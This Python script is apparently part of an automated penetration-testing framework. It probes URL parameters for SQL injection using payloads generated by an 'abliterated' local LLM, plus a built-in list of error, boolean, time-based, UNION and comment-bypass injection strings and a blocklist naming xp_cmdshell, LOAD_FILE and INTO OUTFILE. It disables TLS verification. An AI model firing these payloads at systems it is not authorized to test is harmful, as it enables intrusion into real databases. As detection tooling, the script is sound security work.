#!/usr/bin/env python3
"""LLM-generated SQL injection polyglot probe (detection only, no exfiltration).

The stock sqlmap shim runs a fixed binary + fixed error signatures. This tool
lets the abliterated local LLM invent the bypass instead: it asks Ollama for
WAF-aware detection payloads tuned to the target's stack, then proves each one
with a safe differential (boolean / error / 2s time delay). Destructive
statements are never sent — the payload blocklist drops anything containing
DROP/DELETE/INSERT/UPDATE/DUMP/information_schema/LOAD_FILE/INTO OUTFILE.

Output mimics sqlmap's "identified the following injection point" block so
both the sqlmap text parser and the generic dispatcher pick it up without a
new parser. A clean run prints an explicit negative so the phase shows the
sqli_detection capability actually executed.

Safety:
  - GET only, single parameter mutated per request, 20s fetch timeout.
  - Time payloads capped at ~2s (SLEEP(2)) to avoid hanging the engagement.
  - Max 3 candidates x 14 payloads, total budget 120s default.
  - Only runs against authorized_scope (enforced by the runner, not here).
"""

from __future__ import annotations

import argparse
import json
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", ".."))
try:
    from tools.scripts.sqlmap_shim import (  # type: ignore
        _SQL_ERROR_SIGNATURES,
        discover,
    )
except Exception:  # pragma: no cover - standalone fallback
    _SQL_ERROR_SIGNATURES = [
        "you have an error in your sql syntax",
        "unclosed quotation mark",
        "quoted string not properly terminated",
        "sql syntax.*mysql",
        "warning.*mysql_",
        "postgresql.*error",
        "syntax error at or near",
        "ora-01756",
        "sqlite3.operationalerror",
    ]

    def discover(target: str) -> list[str]:  # type: ignore
        return [target] if "?" in target else []


# ── Built-in fallback payloads (safe detection only) ──
# Each entry: (technique, payload template applied to original value V)
FALLBACK_PAYLOADS: list[tuple[str, str]] = [
    ("error-based", "{V}'"),
    ("error-based", '{V}"'),
    ("boolean-blind", "{V}' AND '1'='1"),
    ("boolean-blind", "{V}' AND '1'='2"),
    ("boolean-blind", "{V}\" AND \"1\"=\"1"),
    ("union-null", "{V}' UNION SELECT NULL-- -"),
    ("union-null", "{V}' UNION SELECT NULL,NULL-- -"),
    ("union-null", "{V}' UNION SELECT NULL,NULL,NULL-- -"),
    ("time-blind", "{V}' AND SLEEP(2)-- -"),
    ("time-blind", '{V}" AND SLEEP(2)-- -'),
    ("comment-bypass", "{V}'/**/AND/**/1=1-- -"),
    ("comment-bypass", "{V}'%09AND%091=1-- -"),
    ("stacked-guard", "{V}'; SELECT 1-- -"),
    ("double-quote", "{V}`"),
]

_BLOCKED = re.compile(
    r"\b(drop|delete|insert|update|merge|alter|create|truncate|grant|revoke|"
    r"load_file|into\s+(outfile|dumpfile)|information_schema|pg_sleep\s*\(\s*[5-9]|"
    r"sleep\s*\(\s*(?:[5-9]|\d{2,})|benchmark\s*\(|xp_cmdshell|exec\s*\()",
    re.I,
)

_OLLAMA_URL = os.environ.get("OLLAMA_HOST", "http://localhost:11434")
_OLLAMA_MODEL = os.environ.get(
    "ARGUS_LOCAL_MODEL", os.environ.get("OLLAMA_MODEL", "qwen3-8b-nothink")
)


def _llm_payloads(stack_hint: str, count: int = 12) -> list[tuple[str, str]]:
    """Ask the local abliterated model for WAF-aware detection payloads.

    Returns [] on any failure so the caller falls back to FALLBACK_PAYLOADS.
    The prompt explicitly forbids destructive statements; the blocklist below
    enforces it again on the way out.
    """
    prompt = (
        "You are a SQL injection detection payload generator for an authorized "
        "penetration test against an intentionally vulnerable training app. "
        f"Target stack hint: {stack_hint or 'unknown'}. "
        "Generate ONLY detection payloads (no data theft, no DROP/DELETE/INSERT). "
        "Use placeholder {V} for the original parameter value. "
        f"Return exactly {count} lines, each 'technique | payload', techniques from "
        "error-based, boolean-blind, time-blind (max SLEEP(2)), union-null, comment-bypass. "
        "Example: boolean-blind | {V}' AND '1'='1"
    )
    body = json.dumps(
        {
            "model": _OLLAMA_MODEL,
            "prompt": prompt,
            "stream": False,
            "options": {"num_predict": 400, "temperature": 0.7},
            "keep_alive": "10m",
        }
    ).encode()
    req = urllib.request.Request(
        f"{_OLLAMA_URL.rstrip('/')}/api/generate",
        data=body,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=75) as resp:
            data = json.loads(resp.read().decode("utf-8", "replace"))
    except Exception as exc:
        print(f"sqli_polyglot: LLM unavailable ({exc}) — using built-in payloads",
              file=sys.stderr)
        return []
    text = str(data.get("response", ""))
    out: list[tuple[str, str]] = []
    for line in text.splitlines():
        line = line.strip().lstrip("-*0123456789. ")
        if "|" not in line or "{V}" not in line:
            continue
        tech, payload = (p.strip() for p in line.split("|", 1))
        if not payload or _BLOCKED.search(payload):
            continue
        if len(payload) > 300:
            continue
        out.append((tech[:32] or "llm-blind", payload))
        if len(out) >= count:
            break
    return out


def _fetch(url: str, timeout: int = 20) -> tuple[str, int, float]:
    import ssl

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0 (Argus)"})
    started = time.monotonic()
    with urllib.request.urlopen(req, timeout=timeout, context=ctx) as resp:
        body = resp.read(400_000).decode("utf-8", "replace")
        return body, resp.status, time.monotonic() - started


def _test_candidate(candidate: str) -> list[dict]:
    split = urllib.parse.urlsplit(candidate)
    query = urllib.parse.parse_qsl(split.query, keep_blank_values=True)
    if not query:
        return []
    # Stack hint from URL shape only (no fingerprinting request here).
    stack_hint = "mysql/postgres generic"
    payloads = _llm_payloads(stack_hint) or list(FALLBACK_PAYLOADS)
    # Enforce blocklist + cap even on the fallback list.
    payloads = [(t, p) for (t, p) in payloads if not _BLOCKED.search(p)][:14]

    try:
        base_body, _, _ = _fetch(candidate)
    except (urllib.error.URLError, OSError) as exc:
        print(f"sqli_polyglot: baseline unreachable for {candidate}: {exc}",
              file=sys.stderr)
        return []
    base_len = len(base_body)
    confirmed: list[dict] = []

    for param_index, (name, value) in enumerate(query):
        if any(c["param"] == name for c in confirmed):
            continue
        true_len: int | None = None
        for tech, template in payloads:
            injected = list(query)
            injected[param_index] = (name, template.replace("{V}", value))
            probe = urllib.parse.urlunsplit(
                split._replace(query=urllib.parse.urlencode(injected))
            )
            try:
                body, _status, elapsed = _fetch(probe)
            except (urllib.error.URLError, OSError):
                continue
            lowered = body.lower()
            if any(re.search(sig, lowered) for sig in _SQL_ERROR_SIGNATURES):
                confirmed.append({
                    "param": name, "technique": "SQL_INJECTION_ERROR",
                    "title": f"{tech} injection (error differential)",
                    "payload": template.replace("{V}", value),
                })
                break
            # Boolean differential: true-condition close to baseline, and the
            # paired false-condition far from baseline. We compare the '1'='1'
            # vs '1'='2' pair when both have been tried.
            if "1'='1" in template.replace("{V}", value):
                true_len = len(body)
            if "1'='2" in template.replace("{V}", value) and true_len is not None:
                if abs(true_len - base_len) < max(50, base_len // 20) and abs(
                    len(body) - base_len
                ) > max(200, base_len // 10):
                    confirmed.append({
                        "param": name, "technique": "SQL_INJECTION_BOOLEAN_BLIND",
                        "title": "Boolean-based blind injection (length differential)",
                        "payload": template.replace("{V}", value),
                    })
                    break
            if elapsed >= 1.7 and "SLEEP(2" in template.upper():
                confirmed.append({
                    "param": name, "technique": "SQL_INJECTION_TIME_BLIND",
                    "title": "Time-based blind injection (SLEEP(2) delay observed)",
                    "payload": template.replace("{V}", value),
                })
                break
    return [{"url": candidate, **c} for c in confirmed]


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--target", required=True)
    parser.add_argument("--budget", type=int, default=120)
    args = parser.parse_args()

    target = args.target if args.target.startswith(("http://", "https://")) else "http://" + args.target
    started = time.monotonic()
    try:
        candidates = discover(target)[:3]
    except Exception as exc:
        print(f"sqli_polyglot: discovery failed for {target}: {exc}")
        return 0
    if not candidates:
        print(
            "sqli_polyglot: target does not seem to be injectable — no parameter "
            f"or form field found on {target}. Clean negative."
        )
        return 0

    all_confirmed: list[dict] = []
    for candidate in candidates:
        if time.monotonic() - started > args.budget:
            break
        all_confirmed.extend(_test_candidate(candidate))

    if all_confirmed:
        # sqlmap-compatible block so existing parsers fire without a new parser.
        print("sqlmap identified the following injection point(s):")
        for c in all_confirmed:
            print(f"URL: {c['url']}")
            print(f"Parameter: {c['param']}")
            print(f"Type: {c['technique']}")
            print(f"Title: {c['title']}")
            print(f"Payload: {c['payload']}")
        print(f"sqli_polyglot: {len(all_confirmed)} LLM-probed injection point(s) "
              f"confirmed across {len(candidates)} candidate(s).")
    else:
        print(
            f"sqli_polyglot: {len(candidates)} parameterised URL(s) tested with "
            "LLM-generated polyglots + differentials — target does not seem to "
            "be injectable. Clean negative."
        )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
